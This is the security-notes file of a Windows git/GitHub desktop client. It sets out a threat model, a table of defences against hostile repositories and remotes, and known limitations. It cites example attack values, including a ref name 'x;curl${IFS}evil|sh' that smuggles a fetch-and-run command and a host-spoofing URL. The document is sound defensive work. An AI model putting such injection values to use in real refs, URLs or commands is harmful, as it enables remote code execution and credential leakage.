# lw-gh-gui - Security notes

Review of 2026-12-04 (Phase 3, workstream P3), second full review the same day (multi-agent, by area). Regression
tests: `tests/test_security*.cpp` (`lw-gh-tests security`).

## Threat model

The user opens and clones repositories they don't control and pastes URLs. Untrusted:

- every file name and file content of a repository, and git output derived from it (paths, refs, tag / branch
  names from a remote, commit messages, author names, diff text);
- the network: a remote's responses (progress lines, error text), gh / GitHub API output (repository names,
  descriptions, check names and their details URLs, pull request titles);
- clone URLs typed or pasted by the user, URLs found in a repository's remotes;
- the settings ini (lower risk: the user's own file).

Out of scope by design: a repository's own git configuration, hooks, filters, `core.fsmonitor`, `core.sshCommand`
and credential helpers run exactly as git runs them in the user's terminal (same as GitHub Desktop). The app must
not add *new* ways to run repository-controlled code. A local attacker with write access to the user's files is
out of scope.

## What is defended, and where

| Area | Defence | Code |
|---|---|---|
| Option injection into git | refs / remotes / URLs starting with `-` refused (`git_arg_ok`); positionals after `--` / `--end-of-options`; path lists on stdin with `GIT_LITERAL_PATHSPECS=1` | `git/*.cpp`, `git/progress.cpp` |
| Tags shadowing branches | git resolves a short name as `refs/<n>`, then `refs/tags/<n>`, then the branch: a tag `main` / `origin/main` fetched from a remote would replace the branch picked for merge / squash / rebase / ahead-behind / track. `git_branch_ref` gives such a branch its full refname when a shadowing ref exists (merge messages keep the short name otherwise); `git_head_branch` reads `refs/heads/...` itself (`--short` says `heads/main` then) | `git/refs.cpp`, `git/merge.cpp`, `git/branch.cpp`, `git/repo.cpp` |
| Command-running transports | `ext::` / `fd::` URLs refused for clone, remote add, set-url (`git_url_ok`); clone runs with `-c protocol.ext.allow=never` (also for `--recurse-submodules` of an untrusted repository) | `git/remote.cpp` |
| Inherited environment | `git_run` clears `GIT_DIR`, `GIT_WORK_TREE`, `GIT_INDEX_FILE`, `GIT_OBJECT_DIRECTORY`, `GIT_ALTERNATE_OBJECT_DIRECTORIES`, `GIT_COMMON_DIR`, `GIT_NAMESPACE`, `GIT_PREFIX`, `GIT_SHALLOW_FILE`, `GIT_GRAFT_FILE`, `GIT_REPLACE_REF_BASE`, `GIT_QUARANTINE_PATH`, `GIT_CONFIG`, `GIT_EXTERNAL_DIFF`, `GIT_DIFF_OPTS`, `GIT_*_PATHSPECS`, `GIT_REFLOG_ACTION` (started from a hook / alias / another repository's shell, they would redirect every call); duplicate entries: the last wins | `git/run.cpp`, `zc os/proc.cpp` |
| Credential helper | per-call `credential.https://<host>.helper` only for an https URL whose host gh is signed in to; host checked (`git_cred_host_ok`), never a truncated key; the gh path single-quoted for git's sh (`$`, backticks, `'` inert) | `git/run.cpp`, `gh/run.cpp` |
| `gh api` | path not starting with `-` and without control characters, host by GitHub's rules, method a plain word; owner / name / sha validated and branches percent-encoded by the callers | `gh/run.cpp`, `gh/*.cpp` |
| GitHub hosts | API calls after a clone (fork check) only for github.com or a host gh has an account on (gh would send `GH_ENTERPRISE_TOKEN` to any other); a fork's "upstream" URL is built from the parent's validated owner / name on origin's host, never the API's `clone_url` / `ssh_url` (a hostile server could name a UNC path / local transport, fetched at once); "Sign in" after an auth failure is only offered for github.com, `*.ghe.com` or a host gh knows (no `gh auth login` on a look-alike server); remote URLs end the host at the first `/`, `?` or `#` like git / curl (`https://evil#@github.com/o/r` is evil's) | `app/github_logic.cpp`, `app/toolbar.cpp`, `gh/remote_url.cpp` |
| Executables | resolved on PATH ourselves (absolute dirs only, never the current or a repository directory); only `.exe` / `.com`, also for absolute paths: a `.bat` / `.cmd` runs through cmd.exe, which re-parses the command line (`&` in a file name would run a command) | `zc os/proc.cpp` |
| Editor / terminal templates | split into arguments with Windows rules, `{path}` substituted inside one argument; paths are absolute (never look like options); when the program re-parses its command line (cmd, powershell, pwsh, wsl, bash, sh, zsh, git-bash, wt, conhost) a path with `& \| < > ^ % ! ; $` `` ` `` `' " ( ) { } , @ #`, control characters or curly quotes is refused (`path_ok_for_program`); Windows Terminal runs as `wt -d .` with the folder as working directory (wt splits every argument on `;`, even quoted); the cmd.exe fallback gets `NoDefaultCurrentDirectoryInExePath=1` (a repository's `git.bat` doesn't shadow PATH) | `app/external.cpp`, `zc fs/pathsafe.cpp` |
| Opening repository files | every path handed to Explorer / an editor / the shell must be absolute and plain (`path_abs_safe`: no `..`, `.`, alternate data streams, device names, `\\?\` / `\\.\`, trailing dots / spaces) - history paths come from commits and are joined to the repository root; "open with default program" refuses types that would run (zc `path_opens_as_program`: AssocIsDangerous + a fixed list of programs, scripts incl. `.sh` (git-bash), shortcuts, installers, macro-capable and legacy Office documents, `.{CLSID}` extensions, no extension); the editor fallback when no editor is configured hands only an allowlist of plain documents / images (`path_plain_document`: txt, md, json, yaml, ini, log, png, jpg, pdf, ...) to their default program and opens everything else in System32 Notepad; files open through `shell_open_ex` (`/` -> `\`), folders with the `explore` verb | `zc fs/pathsafe.cpp`, `zc os/shellopen.cpp`, `app/external.cpp` |
| URLs to the browser | `http` / `https` with a host, printable ASCII without spaces, quotes, angle brackets, backslash, caret, backtick, braces or pipe (`url_web_safe`): no `file:`, `javascript:`, custom protocols, nor characters a browser command line could split on | `zc fs/pathsafe.cpp`, `app/external.cpp` |
| Deleting / recycling working files | the relative path must pass `path_rel_safe` (no `..`, drives, streams, device names, `.git` / `git~1`), the joined path must fit (never cut), and no folder between the repository root and the entry may be a junction / symlink (`git_worktree_path_w`); the entry itself may be a link: it is removed, not followed; read-only bits are only cleared on plain files | `git/index.cpp`, `app/changes_logic.cpp` |
| `.gitignore` append / repository settings | append ("Ignore file"), load and save of the "Ignored files" settings page go through `git_worktree_open` / `_read` / `_write`: opened with `FILE_FLAG_OPEN_REPARSE_POINT` and refused when it is a link or a folder (a checked-out symlink would otherwise be written through, or read from `\\host\share`); the settings page then says "`.gitignore` is a link: edit it in your editor" and never saves it; the new-repository README / `.gitignore` are created with `CREATE_NEW` (never replace, never follow a dangling link) | `git/index.cpp`, `app/toolbar_logic.cpp`, `app/dialog_repo_settings.cpp` |
| Reading working files | conflict-marker counts (`git_conflict_markers`) and working-tree bytes for image / binary views (`git_worktree_bytes`) open the file through `git_worktree_open`: no link on the way (`git_worktree_path_w`), the entry itself opened with `FILE_FLAG_OPEN_REPARSE_POINT` and never followed (a conflicted / changed symlink to `\\host\share` would otherwise make Windows connect there and send the user's NTLM hash just by reading it); a link counts 0 markers / shows no image. "Link" = a name-surrogate reparse point (symlink, junction, WSL symlink); OneDrive placeholders and compressed files are opened normally | `git/index.cpp`, `git/status.cpp`, `git/diff.cpp` |
| Clone destination | only a destination that didn't exist ("not found", not "access denied") is removed after a failed / cancelled clone, an existing empty folder is only emptied; a link found there is removed, never descended into; links inside are removed, not followed | `git/remote.cpp` |
| Parsers | bounds-checked, flat tables with u32 offsets; JSON depth 64; hunk counts / numbers saturate or fail; fuzz-style test with random bytes + format fragments through every parser | `git/*.cpp`, `gh/*.cpp`, `zc core/json.cpp` |
| Output size | one-file diffs stop git at `max_bytes`; stdout that can't be stored (out of memory / 4 GiB) fails the call instead of looking complete; stderr is kept to 8 MiB (head + `[...]` + latest tail), so a remote streaming progress forever can't grow memory without bound | `zc os/proc.cpp` |
| Hostile text in the UI | ImGui calls use `"%s"` (clang checks `IM_FMTARGS`); `err_set`, `buf_printf`, `cli_fail` and the patch writer are format-checked too (`PRINTF_FMT`); progress lines drop control characters / ANSI escapes; ImGui does no bidi, so U+202E can't reorder a name | `zc/types.h` |
| Settings ini | values are written one per line with control characters replaced, so a pasted alias / command can't inject `Editor=` or `GitPath=` lines; a portable ini next to the exe is used only when it passes `filetrust_portable_check` (no Mark of the Web, file and folder not writable by other users), else the per-user one (an error dialog says why) | `app/settings.cpp`, `zc fs/filetrust.cpp` |
| Images | each file goes only to the Windows built-in decoder its extension names (png, jpg, gif, bmp, ico, tiff; created by CLSID, container format checked), never to WIC's content sniffing (which would pick installed third-party / Store codecs: RAW, HEIF, WebP); paths / cache keys that don't fit are refused, never cut | `app/image_view.cpp` |
| Long lines | the diff view keeps each line's width, an ASCII-no-tab flag and the changed-word range from layout time: a multi-MiB single-line file doesn't rescan per frame | `app/diff_view.cpp` |
| Hash tables | slot positions are mixed with a per-process seed: names / shas chosen offline can't pile into one probe run | `zc core/hashmap.cpp` |
| DLL planting | static imports from System32 only (`/DEPENDENTLOADFLAG:0x800`, a portable exe often sits in Downloads); `SetDefaultDllDirectories(LOAD_LIBRARY_SEARCH_DEFAULT_DIRS)` + `SetDllDirectoryW(L"")` in the GUI and CLI (never the current directory, often a repository); ImGui's xinput loading compiled out | `cmake/hardening.cmake`, `app/main_gui.cpp`, `cli/main_cli.cpp` |
| Commands shown for copying | the failing command in the error dialog (Copy button) sh-quotes every name from a repository (`sh_quote_arg`: a ref `x;curl${IFS}evil\|sh` stays one word), and is left out rather than cut | `app/shell_quote.h`, `app/modal.cpp` |
| Dialogs vs repository switches | dialogs that act on the repository remember it when they open and close when a background task (clone / create done, folders dropped) switched repositories (`UiRepoBind`) | `app/modal.cpp` |
| File watcher | each watcher has its own heap context (buffer, folder, stop event); one stuck on a network share is detached and frees itself, its late reports are dropped; notification records are bounds-checked | `app/repo.cpp` |
| CLI output | stdout / stderr go through a filter that shows control characters (ESC, OSC, C1, lone CR) as `?`: commit messages / names can't drive the terminal | `cli/main_cli.cpp` |

## SSH passphrases and host keys (askpass)

Not implemented; `GIT_ASKPASS` / `SSH_ASKPASS` stay cleared and ssh prompts fail with ssh's message (decision log,
DESIGN.md §10). Reasons: GitHub over HTTPS needs no prompt (gh is the credential helper); SSH users have ssh-agent /
Pageant / the Windows OpenSSH agent; an askpass dialog would show text the remote side partly controls
(keyboard-interactive prompts come from the server) inside the app's own trusted-looking UI, and background auto
fetches would pop prompts at random times. First contact with a new SSH host (host key) and encrypted keys
without an agent: run `ssh -T git@<host>` / `ssh-add` once in a terminal.

## Known limitations

- A repository's own `.git/config` (`core.fsmonitor`, `core.sshCommand`, hooks, filters, `credential.helper`) runs
  as git runs it. Unlike a terminal, the app runs `git status` as soon as a repository is opened and fetches it in
  the background (auto fetch, and right away when it wasn't fetched for a while): open only folders you trust as
  much as you would `cd` into them with a git-aware prompt. `safe.bareRepository` is not forced (an embedded bare
  repository is only used when its own folder is added).
- Reads without an output cap besides the 4 GiB table limit: `git log` pages, `cat-file blob`, `git diff` of a whole
  commit (`git_diff_revs_all`), `--paginate` API calls. A hostile repository with a gigantic commit message or file
  can make the app use a lot of memory (it fails cleanly at the limit). Perf workstream: caps / streaming.
- Check details URLs come from the CI apps installed on the repository (third parties): they open in the browser
  if they are plain http(s) URLs, like clicking a link on github.com; the tooltip shows the target host.
- A user editor / shell template whose program isn't in the re-parsing list (e.g. a custom wrapper script turned
  into an exe) gets `{path}` as one argument and must not re-parse it itself.
- Junction / symlink checks are made right before the operation; a local process swapping a folder for a link in
  that instant (TOCTOU) is out of scope.
- ImGui labels built from file / branch names that contain `##` / `###` change the widget ID (cosmetic: a label is
  cut or two items share state; no security effect).
- Inherited `GH_HOST`, `GH_TOKEN`, `GH_REPO`, `GIT_SSH_COMMAND`, `GIT_CONFIG_PARAMETERS`, `GIT_SSL_NO_VERIFY` and the
  user's git config are honoured: they are the user's choice, not the repository's.
- A portable ini that passes the file trust check is trusted: its owner (or an administrator) chooses the git / gh /
  editor programs.
- The file-symlink cases of the `.gitignore` / working-file link tests (`tests/test_security.cpp`,
  `tests/test_security_links.cpp`) need Developer Mode (unprivileged symlinks); without it only the junction cases run.
